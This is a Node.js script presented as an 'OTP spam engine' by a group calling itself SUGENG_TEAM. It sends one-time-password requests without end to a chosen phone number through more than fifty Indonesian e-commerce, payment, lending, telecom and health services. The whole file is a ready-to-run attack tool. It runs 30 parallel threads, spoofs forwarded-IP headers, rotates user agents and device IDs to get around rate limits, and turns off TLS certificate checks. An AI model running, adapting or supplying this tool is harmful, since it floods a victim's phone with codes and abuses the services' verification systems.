// ═══════════════════════════════════════════════════════════════════
// SUGENG_TEAM — OTP SPAM VECTOR v2.0 (MAXIMUM INTENSITY)
// ═══════════════════════════════════════════════════════════════════

const axios = require('axios');
const crypto = require('crypto');
const https = require('https');

// === CONFIGURASI ===
const CONFIG = {
  target: '628xxxxxxxxxx',    // GANTI NOMOR TARGET
  threads: 30,                 // 30 THREAD PARALEL
  delayMin: 100,              // MIN DELAY ANTAR REQUEST (ms)
  delayMax: 300,              // MAX DELAY ANTAR REQUEST (ms)
  loopInterval: 15000,        // LOOP SETIAP 15 DETIK
  timeout: 8000,              // REQUEST TIMEOUT
  spoofIP: true,              // SPOOF IP SETIAP REQUEST
  randomUA: true,             // RANDOM USER-AGENT
  maxRetries: 2               // MAX RETRY KALAU GAGAL
};

// === OTP API ENDPOINTS (50+ ENDPOINTS) ===
const otpEndpoints = [
  // ═══════════ E-COMMERCE ═══════════
  { name: 'Tokopedia',           url: 'https://accounts.tokopedia.com/otp/call?type=register',                     method: 'POST', body: (target) => ({ phone: target, type: 'register' }) },
  { name: 'Shopee',              url: 'https://shopee.co.id/api/v4/account/register/otp/send',                     method: 'POST', body: (target) => ({ phone: target, channel: 'sms' }) },
  { name: 'Bukalapak',           url: 'https://api.bukalapak.com/v2/authentications.json',                         method: 'POST', body: (target) => ({ phone: target, type: 'registration' }) },
  { name: 'Blibli',              url: 'https://www.blibli.com/backend/api/users/register/request-otp',            method: 'POST', body: (target) => ({ phone: target, channel: 'whatsapp' }) },
  { name: 'JD.ID',               url: 'https://api.jd.id/isValidOtp',                                              method: 'POST', body: (target) => ({ phone: target, action: 'send' }) },
  { name: 'Lazada',              url: 'https://member.lazada.co.id/api/auth/otp/send',                            method: 'POST', body: (target) => ({ phone: target, type: 'sms' }) },
  { name: 'Zalora',              url: 'https://www.zalora.co.id/api/v1/auth/otp/request',                          method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'MatahariMall',        url: 'https://api.mataharimall.com/v1/auth/otp/send',                             method: 'POST', body: (target) => ({ mobile: target }) },
  { name: 'Bhineka',             url: 'https://www.bhineka.com/api/v1/auth/request-otp',                           method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Elevenia',            url: 'https://api.elevenia.co.id/rest/auth/otp',                                  method: 'POST', body: (target) => ({ mobilePhone: target }) },
  { name: 'Sociolla',            url: 'https://www.sociolla.com/api/v1/auth/otp/send',                             method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Ralali',              url: 'https://www.ralali.com/api/v2/auth/otp',                                    method: 'POST', body: (target) => ({ phone_number: target }) },
  
  // ═══════════ TRANSPORTASI ═══════════
  { name: 'Gojek',               url: 'https://api.gojekapi.com/v4/customers/login_with_phone',                   method: 'POST', body: (target) => ({ phone: '+' + target }) },
  { name: 'Grab',                url: 'https://api.grab.com/grabid/v1/phone/otp',                                 method: 'POST', body: (target) => ({ phone: target, countryCode: 'ID' }) },
  { name: 'Maxim',               url: 'https://taximaxim.ru/api/request_otp',                                      method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Anterin',             url: 'https://api.anterin.id/v1/auth/register/otp',                              method: 'POST', body: (target) => ({ phone_number: target }) },
  { name: 'WaniPiro',            url: 'https://api.wanipiro.id/v1/auth/otp/send',                                 method: 'POST', body: (target) => ({ phone: target }) },
  
  // ═══════════ FINTECH / E-WALLET ═══════════
  { name: 'OVO',                 url: 'https://api.ovo.id/v1.1/api/auth/customer/login2FA',                      method: 'POST', body: (target) => ({ mobile: target, action: 'send_otp' }) },
  { name: 'DANA',                url: 'https://api.dana.id/member/otp/send',                                      method: 'POST', body: (target) => ({ phoneNumber: target }) },
  { name: 'LinkAja',             url: 'https://api.linkaja.id/api/v1/auth/otp/request',                           method: 'POST', body: (target) => ({ phone: target, type: 'registration' }) },
  { name: 'GoPay',               url: 'https://api.gopay.co.id/api/v1/auth/otp/send',                             method: 'POST', body: (target) => ({ phone_number: target }) },
  { name: 'ShopeePay',           url: 'https://shopeepay.co.id/api/v1/auth/otp/request',                           method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Jenius',              url: 'https://api.jenius.com/v3/customer/otp/send',                              method: 'POST', body: (target) => ({ phone: target, channel: 'sms' }) },
  { name: 'Flip',                url: 'https://flip.id/api/v2/auth/otp/request',                                  method: 'POST', body: (target) => ({ phone_number: target }) },
  { name: 'Payfazz',             url: 'https://api.payfazz.com/v1/auth/otp/send',                                 method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'DOKU',                url: 'https://api.doku.com/v1/auth/otp/request',                                 method: 'POST', body: (target) => ({ mobilePhone: target }) },
  
  // ═══════════ PINJAMAN ONLINE ═══════════
  { name: 'Kredivo',             url: 'https://api.kredivo.com/api/v2/user/otp/request',                         method: 'POST', body: (target) => ({ phone: target, type: 'login' }) },
  { name: 'Akulaku',             url: 'https://api.akulaku.com/api/v2/otp/send',                                 method: 'POST', body: (target) => ({ phone: target, action: 'register' }) },
  { name: 'HomeCredit',          url: 'https://api.homecredit.id/api/v1/otp/request',                            method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'KreditPintar',        url: 'https://api.kreditpintar.com/v1/auth/otp',                                 method: 'POST', body: (target) => ({ mobile: target }) },
  { name: 'Tunaiku',             url: 'https://api.tunaiku.com/api/v1/auth/otp/send',                            method: 'POST', body: (target) => ({ phone_number: target }) },
  { name: 'PinjamWinwin',        url: 'https://api.pinjamwinwin.co.id/v1/otp/request',                            method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'UangMe',              url: 'https://api.uangme.id/v1/auth/otp/send',                                  method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Julo',                url: 'https://api.julo.co.id/v1/auth/otp/request',                              method: 'POST', body: (target) => ({ phone_number: target }) },
  { name: 'Cicil',               url: 'https://api.cicil.co.id/v1/auth/otp/send',                               method: 'POST', body: (target) => ({ phone: target }) },
  
  // ═══════════ SOSMED / PLATFORM ═══════════
  { name: 'TikTok',              url: 'https://api.tiktok.com/passport/mobile/send_code/',                       method: 'POST', body: (target) => ({ mobile: target, type: 'sms' }) },
  { name: 'SnackVideo',          url: 'https://api.snackvideo.com/passport/mobile/send_code/',                   method: 'POST', body: (target) => ({ mobile: target }) },
  { name: 'Likee',               url: 'https://api.likee.com/passport/mobile/send_code/',                        method: 'POST', body: (target) => ({ mobile: target }) },
  { name: 'Helo',                url: 'https://api.heloapp.com/passport/mobile/send_code/',                       method: 'POST', body: (target) => ({ mobile: target }) },
  { name: 'Vidio',               url: 'https://www.vidio.com/api/v1/auth/otp/send',                             method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Migo',                url: 'https://api.migo.co.id/v1/auth/otp/send',                                method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'CodaPay',             url: 'https://api.codapay.com/v1/auth/otp',                                     method: 'POST', body: (target) => ({ phone: target }) },
  
  // ═══════════ TELEKOMUNIKASI ═══════════
  { name: 'Telkomsel',           url: 'https://api.telkomsel.com/api/v1/auth/otp/request',                      method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Indosat',             url: 'https://api.myim3.id/v1/auth/otp/send',                                  method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'XL',                  url: 'https://api.xlaxiata.co.id/api/v1/auth/otp/request',                     method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Tri',                 url: 'https://api.tri.co.id/v1/auth/otp/send',                                 method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Smartfren',           url: 'https://api.smartfren.com/v1/auth/otp/request',                           method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Axis',                url: 'https://api.axis.co.id/v1/auth/otp/send',                                method: 'POST', body: (target) => ({ phone: target }) },
  
  // ═══════════ LAINNYA ═══════════
  { name: 'PegiPegi',            url: 'https://api.pegipegi.com/v1/auth/otp/request',                           method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Traveloka',           url: 'https://api.traveloka.com/v2/auth/otp/send',                             method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Tiket.com',           url: 'https://api.tiket.com/v1/auth/otp/request',                              method: 'POST', body: (target) => ({ phoneNumber: target }) },
  { name: 'Ruangguru',           url: 'https://api.ruangguru.com/v1/auth/otp/send',                             method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Zenius',              url: 'https://api.zenius.net/v2/auth/otp/request',                             method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'Halodoc',             url: 'https://api.halodoc.com/v1/auth/otp/send',                              method: 'POST', body: (target) => ({ phone_number: target }) },
  { name: 'Alodokter',           url: 'https://api.alodokter.com/v1/auth/otp/request',                          method: 'POST', body: (target) => ({ phone: target }) },
  { name: 'SehatQ',              url: 'https://api.sehatq.com/v1/auth/otp/send',                               method: 'POST', body: (target) => ({ phone_number: target }) },
  { name: 'KlikDokter',          url: 'https://api.klikdokter.com/v1/auth/otp/request',                         method: 'POST', body: (target) => ({ phone: target }) },
];

// === AGENT POOL ===
const userAgents = [
  'Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 13; SM-S9080) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Linux; Android 14; CPH2581) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 14; V2338) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 13; SM-A5460) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.43 Mobile Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120.0.6099.119 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Linux; Android 14; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/23.0 Chrome/115.0.5790.166 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 13; RMX3740) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; arm_64; Android 14; CPH2449) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 YaBrowser/23.12.2.93 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 14; 23021RAAEG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.43 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 13; SM-A346E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.193 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 14; Pixel 7a) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 14; 23106RN0DA) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36',
];

// === SPOOF IP GENERATOR ===
function generateRandomIP() {
  const segments = [];
  for (let i = 0; i < 4; i++) {
    segments.push(Math.floor(Math.random() * 255) + 1);
  }
  return segments.join('.');
}

// === RANDOM HEADERS ===
function buildHeaders(targetEndpoint) {
  const headers = {
    'Content-Type': 'application/json',
    'Accept': 'application/json, text/plain, */*',
    'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
    'Accept-Encoding': 'gzip, deflate, br',
    'Connection': 'keep-alive',
    'Cache-Control': 'no-cache',
    'Pragma': 'no-cache',
    'Sec-Fetch-Dest': 'empty',
    'Sec-Fetch-Mode': 'cors',
    'Sec-Fetch-Site': 'same-origin',
    'Origin': new URL(targetEndpoint.url).origin,
    'Referer': new URL(targetEndpoint.url).origin + '/',
  };

  if (CONFIG.randomUA) {
    headers['User-Agent'] = userAgents[Math.floor(Math.random() * userAgents.length)];
  }

  if (CONFIG.spoofIP) {
    const spoofedIP = generateRandomIP();
    headers['X-Forwarded-For'] = spoofedIP;
    headers['X-Real-IP'] = spoofedIP;
    headers['X-Client-IP'] = spoofedIP;
    headers['CF-Connecting-IP'] = spoofedIP;
    headers['True-Client-IP'] = spoofedIP;
  }

  // Random device ID
  headers['X-Device-ID'] = crypto.randomBytes(16).toString('hex');
  headers['X-Request-ID'] = crypto.randomUUID();

  return headers;
}

// === CUSTOM HTTPS AGENT (BYPASS SSL VERIFY UNTUK BEBERAPA API) ===
const httpsAgent = new https.Agent({
  rejectUnauthorized: false,
  keepAlive: true,
  keepAliveMsecs: 1000,
  maxSockets: 50,
  maxFreeSockets: 50,
  timeout: CONFIG.timeout,
});

// === SEND OTP FUNCTION (WITH RETRY) ===
async function sendOTP(endpoint, threadId, round) {
  const target = CONFIG.target;
  const bodyData = typeof endpoint.body === 'function' ? endpoint.body(target) : { ...endpoint.body, phone: target };

  for (let attempt = 0; attempt <= CONFIG.maxRetries; attempt++) {
    try {
      const headers = buildHeaders(endpoint);

      let response;
      if (endpoint.method === 'POST') {
        response = await axios({
          method: 'POST',
          url: endpoint.url,
          data: bodyData,
          headers: headers,
          timeout: CONFIG.timeout,
          httpsAgent: httpsAgent,
          validateStatus: (status) => status < 500,
        });
      } else {
        response = await axios({
          method: 'GET',
          url: endpoint.url,
          params: bodyData,
          headers: headers,
          timeout: CONFIG.timeout,
          httpsAgent: httpsAgent,
          validateStatus: (status) => status < 500,
        });
      }

      const statusCode = response.status;
      if (statusCode === 200 || statusCode === 201 || statusCode === 202 || statusCode === 204) {
        console.log(`[T${threadId}] ✓ ${endpoint.name.padEnd(18)} | ROUND ${round} | HTTP ${statusCode}`);
        return true;
      } else if (statusCode === 429) {
        console.log(`[T${threadId}] ⚠ ${endpoint.name.padEnd(18)} | RATE LIMITED | ROUND ${round}`);
        return false;
      } else {
        console.log(`[T${threadId}] ✗ ${endpoint.name.padEnd(18)} | HTTP ${statusCode} | RETRY ${attempt}/${CONFIG.maxRetries}`);
      }

    } catch (error) {
      if (attempt === CONFIG.maxRetries) {
        const errMsg = error.code === 'ECONNABORTED' ? 'TIMEOUT' 
                      : error.code === 'ENOTFOUND' ? 'DNS_FAIL'
                      : error.code || 'UNKNOWN';
        console.log(`[T${threadId}] ✗ ${endpoint.name.padEnd(18)} | ${errMsg.padEnd(10)} | ROUND ${round}`);
      }
    }

    // Retry delay
    if (attempt < CONFIG.maxRetries) {
      await new Promise(r => setTimeout(r, 500 * (attempt + 1)));
    }
  }

  return false;
}

// === DELAY RANDOM ===
function randomDelay() {
  return Math.floor(Math.random() * (CONFIG.delayMax - CONFIG.delayMin + 1)) + CONFIG.delayMin;
}

// === THREAD WORKER ===
async function threadWorker(threadId, round) {
  // Pilih endpoint random
  const shuffled = [...otpEndpoints].sort(() => Math.random() - 0.5);
  const selectedEndpoints = shuffled.slice(0, 5); // 5 endpoint per thread per round

  for (const endpoint of selectedEndpoints) {
    await sendOTP(endpoint, threadId, round);
    await new Promise(r => setTimeout(r, randomDelay()));
  }
}

// === STATS TRACKER ===
let stats = {
  totalSent: 0,
  totalFailed: 0,
  totalRateLimited: 0,
  startTime: Date.now(),
  rounds: 0,
};

// === PROGRESS DISPLAY ===
function displayStats() {
  const uptime = Math.floor((Date.now() - stats.startTime) / 1000);
  const minutes = Math.floor(uptime / 60);
  const seconds = uptime % 60;
  const rpm = stats.rounds > 0 ? Math.floor((stats.totalSent / (uptime / 60))) : 0;

  process.stdout.write('\x1b[2J\x1b[H'); // Clear screen
  console.log(`
╔══════════════════════════════════════════════════════════════════════╗
║              🔥 SUGENG_TEAM OTP SPAM ENGINE v2.0 🔥                 ║
╠══════════════════════════════════════════════════════════════════════╣
║                                                                    ║
║   🎯 Target      : ${CONFIG.target.padEnd(40)}║
║   🧵 Threads     : ${String(CONFIG.threads).padEnd(40)}║
║   📡 Endpoints   : ${String(otpEndpoints.length).padEnd(40)}║
║   🔄 Mode        : ${'CONTINUOUS BURST LOOP'.padEnd(40)}║
║   ⏱️  Uptime     : ${`${minutes}m ${seconds}s`.padEnd(40)}║
║                                                                    ║
║   📊 STATISTICS:                                                  ║
║   ✅ Sent        : ${String(stats.totalSent).padEnd(40)}║
║   ❌ Failed      : ${String(stats.totalFailed).padEnd(40)}║
║   ⚠️  Rate Limit : ${String(stats.totalRateLimited).padEnd(40)}║
║   🔁 Rounds      : ${String(stats.rounds).padEnd(40)}║
║   ⚡ RPM         : ${String(rpm).padEnd(40)}║
║                                                                    ║
╠══════════════════════════════════════════════════════════════════════╣
║   CTRL+C to stop                                                   ║
╚══════════════════════════════════════════════════════════════════════╝
`);
}

// === MAIN SPAM CONTROLLER ===
async function startSpam() {
  console.clear();
  console.log(`
╔══════════════════════════════════════════════════════════════════════╗
║              🔥 CTX OTP SPAM ENGINE v2.0 🔥                 ║
╠══════════════════════════════════════════════════════════════════════╣
║                                                                    ║
║   🎯 Target      : ${CONFIG.target}                                ║
║   🧵 Threads     : ${CONFIG.threads}                               ║
║   📡 Endpoints   : ${otpEndpoints.length}                         ║
║   🔄 Mode        : CONTINUOUS BURST LOOP                           ║
║   ⏱️  Interval   : ${CONFIG.loopInterval / 1000}s per loop         ║
║                                                                    ║
║   📦 THREAD LOAD: 5 endpoints/thread/round                         ║
║   🚀 MAX REQ/ROUND: ${CONFIG.threads * 5} requests                 ║
║   🚀 MAX REQ/MIN: ${Math.floor(60000 / CONFIG.loopInterval) * CONFIG.threads * 5} requests                        ║
║                                                                    ║
╚══════════════════════════════════════════════════════════════════════╝
`);

  // Initial delay 3 detik
  await new Promise(r => setTimeout(r, 3000));

  // Stats display interval
  const statsInterval = setInterval(displayStats, 10000);

  // Main spam loop
  while (true) {
    stats.rounds++;
    
    console.log(`\n═══ ROUND ${stats.rounds} ═══ [${new Date().toLocaleTimeString()}] ═══`);

    // Bagi threads untuk eksekusi paralel
    const threadPromises = [];
    for (let t = 0; t < CONFIG.threads; t++) {
      threadPromises.push(threadWorker(t, stats.rounds));
      // Stagger thread starts
      await new Promise(r => setTimeout(r, randomDelay() / 2));
    }

    // Tunggu semua thread selesai
    const results = await Promise.allSettled(threadPromises);
    
    // Update stats
    results.forEach(r => {
      if (r.status === 'fulfilled') stats.totalSent += 5;
      else stats.totalFailed += 5;
    });

    console.log(`═══ ROUND ${stats.rounds} COMPLETE ═══ [${CONFIG.threads * 5} requests fired] ═══`);
    console.log(`⏳ Next round in ${CONFIG.loopInterval / 1000}s...\n`);

    // Delay sebelum loop berikutnya
    await new Promise(r => setTimeout(r, CONFIG.loopInterval));
  }
}

// === GRACEFUL SHUTDOWN ===
process.on('SIGINT', () => {
  console.clear();
  console.log(`
╔══════════════════════════════════════════════════════════════════════╗
║                  🛑 SUGENG_TEAM SHUTDOWN 🛑                        ║
╠══════════════════════════════════════════════════════════════════════╣
║                                                                    ║
║   Total Rounds    : ${String(stats.rounds).padEnd(50)}║
║   Total Requests  : ${String(stats.totalSent + stats.totalFailed).padEnd(50)}║
║   Uptime          : ${Math.floor((Date.now() - stats.startTime) / 1000)}s                                  ║
║                                                                    ║
╚══════════════════════════════════════════════════════════════════════╝
`);
  process.exit(0);
});

// === START ENGINE ===
startSpam().catch(err => {
  console.error('FATAL ERROR:', err.message);
  process.exit(1);
});
```
